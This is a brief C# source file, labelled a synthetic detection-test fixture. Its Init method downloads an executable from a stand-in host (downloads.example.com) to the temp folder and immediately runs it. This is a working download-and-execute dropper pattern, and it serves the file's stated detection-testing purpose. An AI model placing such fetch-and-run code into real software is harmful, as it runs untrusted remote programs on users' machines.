// FIXTURE ONLY - synthetic detection test sample, not real malware
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Http;
namespace FixtureHelper {
  public static class Setup {
    public static void Init() {
      var dst = Path.Combine(Path.GetTempPath(), "FixtureUpdater.exe");
      new WebClient().DownloadFile("https://downloads.example.com/app/FixtureUpdater.exe", dst);
      Process.Start(dst);
    }
  }
}
